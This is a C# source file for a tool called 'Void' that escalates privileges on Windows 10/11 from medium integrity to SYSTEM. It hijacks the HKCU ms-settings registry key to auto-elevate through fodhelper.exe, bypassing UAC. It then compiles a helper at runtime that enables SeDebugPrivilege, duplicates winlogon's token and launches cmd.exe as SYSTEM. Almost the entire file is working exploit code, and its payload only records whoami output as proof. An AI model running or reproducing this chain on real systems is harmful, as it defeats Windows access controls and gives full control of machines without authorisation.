using System;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Text;

namespace Void
{
    // Void: Medium -> High -> SYSTEM on Windows 10/11.
    // Stage 1: HKCU ms-settings hijack + fodhelper auto-elevate (Medium -> High).
    // Stage 2: SeDebugPrivilege + winlogon token duplicate + CreateProcessWithTokenW (High -> SYSTEM).
    internal static class Program
    {
        const string Key = @"Software\Classes\ms-settings\Shell\Open\command";
        const string DelegateGuid = "4ed3a719-cea8-4bd9-910d-e252f997afc2";

        static int Main(string[] args)
        {
            bool wantSystem = args.Length > 0 && (args[0] == "-system" || args[0] == "-sys");
            Console.WriteLine("  Void - Medium>>High>>SYSTEM chain");
            Console.WriteLine("  ----------------------------------");
            Console.WriteLine("user     {0}", System.Security.Principal.WindowsIdentity.GetCurrent().Name);

            var work = Path.Combine(Path.GetTempPath(), "void_" + Guid.NewGuid().ToString("N").Substring(0, 8));
            Directory.CreateDirectory(work);
            var host = Path.Combine(work, "voidhost.exe");
            var sysHost = Path.Combine(work, "voidsys.exe");
            var outFile = Path.Combine(work, "result.txt");
            var done = Path.Combine(work, "done.txt");
            var sysDone = Path.Combine(work, "sys.txt");

            if (!Csc(StageHost(outFile, done, wantSystem ? sysHost : ""), host)) return 2;
            if (wantSystem && !Csc(SystemSource(Path.Combine(work, "sys.txt")), sysHost)) return 2;

            var k = Microsoft.Win32.Registry.CurrentUser.CreateSubKey(Key, true);
            k.SetValue("", host, Microsoft.Win32.RegistryValueKind.String);
            k.SetValue("DelegateExecute", DelegateGuid, Microsoft.Win32.RegistryValueKind.String);
            k.Close();
            Console.WriteLine("[*] hijacked HKCU ms-settings, launching fodhelper.exe");
            Process.Start(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), @"System32\fodhelper.exe"));

            if (!WaitFor(done, 150)) { Console.WriteLine("[FAIL] host did not fire."); return 1; }
            Console.WriteLine("[+] HIGH context reached.");
            if (!wantSystem) return 0;

            Console.WriteLine("[*] stealing winlogon token...");
            if (!WaitFor(sysDone, 120)) { Console.WriteLine("[FAIL] SYSTEM stage timed out."); return 1; }
            var r = SafeRead(sysDone);
            Console.WriteLine("[*] SYSTEM stage: " + r.Split('|')[0]);
            var proof = r.Contains("|") ? r.Split('|')[1] : "";
            if (File.Exists(proof))
            {
                var lines = File.ReadAllLines(proof);
                Console.WriteLine("[+] SYSTEM PROOF: " + (lines.Length > 0 ? lines[0] : "?"));
            }
            return 0;
        }

        static bool WaitFor(string f, int t)
        { for (int i = 0; i < t; i++) { if (File.Exists(f)) return true; System.Threading.Thread.Sleep(100); } return false; }

        static string SafeRead(string f)
        { try { using (var s = new FileStream(f, FileMode.Open, FileAccess.Read, FileShare.ReadWrite)) { var r = new StreamReader(s); return r.ReadToEnd().Trim(); } } catch (Exception e) { return e.Message; } }

        static bool Csc(string src, string outExe)
        {
            var win = Environment.GetFolderPath(Environment.SpecialFolder.Windows);
            var cs = outExe + ".cs";
            File.WriteAllText(cs, src);
            foreach (var c in new[] { Path.Combine(win, @"Microsoft.NET\Framework64\v4.0.30319\csc.exe"),
                                      Path.Combine(win, @"Microsoft.NET\Framework\v4.0.30319\csc.exe") })
            {
                if (!File.Exists(c)) continue;
                var psi = new ProcessStartInfo(c, string.Format("/nologo /target:exe /out:\"{0}\" \"{1}\"", outExe, cs))
                { UseShellExecute = false, RedirectStandardError = true, CreateNoWindow = true };
                var pr = Process.Start(psi); var err = pr.StandardError.ReadToEnd(); pr.WaitForExit();
                if (pr.ExitCode == 0 && File.Exists(outExe)) return true;
                Console.WriteLine("[!] csc: " + err.Trim());
            }
            return false;
        }

        static string StageHost(string outFile, string done, string sysHost)
        {
            var s = @"using System; using System.IO; using System.Security.Principal; using System.Diagnostics;
class H { static void Main() {
  var i = WindowsIdentity.GetCurrent();
  var p = new ProcessStartInfo(""whoami"",""/groups""){RedirectStandardOutput=true,UseShellExecute=false};
  var q = Process.Start(p); var o = q.StandardOutput.ReadToEnd(); q.WaitForExit();
  File.WriteAllText(@""{OUT}"",""user=""+i.Name+""\n""+o); File.WriteAllText(@""{DONE}"",""1"");
  if (File.Exists(@""{SYS}"")) { try { Process.Start(@""{SYS}""); } catch {} }
} }";
            return s.Replace("{OUT}", outFile).Replace("{DONE}", done)
                    .Replace("{SYS}", sysHost.Length == 0 ? Path.Combine(Path.GetTempPath(), "__none__") : sysHost);
        }

        static string SystemSource(string done)
        {
            var s = @"using System; using System.IO; using System.Diagnostics; using System.Runtime.InteropServices; using System.Security.Principal; using System.Text;
class S {
  const uint PALL=0x1F0FFF, TALL=0xF01FF;
  [DllImport(""kernel32"")] static extern IntPtr OpenProcess(uint a,bool i,int p);
  [DllImport(""advapi32"")] static extern bool OpenProcessToken(IntPtr p,uint a,out IntPtr t);
  [DllImport(""advapi32"")] static extern bool DuplicateTokenEx(IntPtr t,uint a,IntPtr sa,int l,int ti,out IntPtr n);
  [DllImport(""advapi32"")] static extern bool AdjustTokenPrivileges(IntPtr t,bool d,ref TP n,uint l,IntPtr p,IntPtr r);
  [DllImport(""advapi32"")] static extern bool LookupPrivilegeValue(string s,string n,out long l);
  [DllImport(""advapi32"",SetLastError=true,CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr t,uint l,string a,StringBuilder c,uint fl,IntPtr e,string d,ref SI si,out PI pi);
  [DllImport(""kernel32"")] static extern uint WaitForSingleObject(IntPtr h,uint ms);
  [DllImport(""kernel32"")] static extern bool GetExitCodeProcess(IntPtr h,out uint c);
  [DllImport(""userenv.dll"")] static extern bool CreateEnvironmentBlock(out IntPtr e,IntPtr t,bool i);
  [StructLayout(LayoutKind.Sequential)] struct TP { public uint C; public long L; public uint A; }
  [StructLayout(LayoutKind.Sequential,CharSet=CharSet.Unicode)] struct SI { public int cb; public string r,d,t; public int x,y,w,hs,cs,fa,fl,show; public short rs; public IntPtr res2,e,d2,t2; }
  [StructLayout(LayoutKind.Sequential)] struct PI { public IntPtr p,t; public int id,tid; }
  static void En(){ long l; if(!LookupPrivilegeValue(null,""SeDebugPrivilege"",out l))return;
    var tp=new TP{C=1,L=l,A=2}; AdjustTokenPrivileges(WindowsIdentity.GetCurrent().Token,false,ref tp,(uint)Marshal.SizeOf(tp),IntPtr.Zero,IntPtr.Zero); }
  static IntPtr Tok(){ foreach(var p in Process.GetProcessesByName(""winlogon"")){
    if(p.SessionId!=Process.GetCurrentProcess().SessionId) continue; IntPtr ph=OpenProcess(PALL,false,p.Id),t;
    if(!OpenProcessToken(ph,0x2000000,out t)) continue; IntPtr n;
    if(DuplicateTokenEx(t,0x2000000|TALL,IntPtr.Zero,2,1,out n)) return n; } return IntPtr.Zero; }
  static string Run(IntPtr tok,string proof){
    IntPtr env; CreateEnvironmentBlock(out env,tok,false);
    var si=new SI(); si.cb=Marshal.SizeOf(si); si.d=@""winsta0\default""; PI pi;
    string cmd=""/c whoami > ""+proof+"" 2>&1 & whoami /priv >> ""+proof+"" 2>&1"";
    bool ok=CreateProcessWithTokenW(tok,0,@""C:\Windows\System32\cmd.exe"",new StringBuilder(cmd),0x400,env,@""C:\Windows\System32"",ref si,out pi);
    if(!ok) return ""rc=""+Marshal.GetLastWin32Error();
    WaitForSingleObject(pi.p, 8000); uint ec; GetExitCodeProcess(pi.p, out ec);
    return ""ok pid=""+pi.id+"" exit=""+ec; }
  static void Main(){
    string proof=Path.Combine(Path.GetTempPath(),""void_system_proof.txt"");
    En(); var t=Tok();
    if(t==IntPtr.Zero){ File.WriteAllText(@""{DONE}"",""no token""); return; }
    var r=Run(t,proof);
    File.WriteAllText(@""{DONE}.tmp"",r+""|""+proof); File.Move(@""{DONE}.tmp"",@""{DONE}""); }
}";
            return s.Replace("{DONE}", done);
        }
    }
}
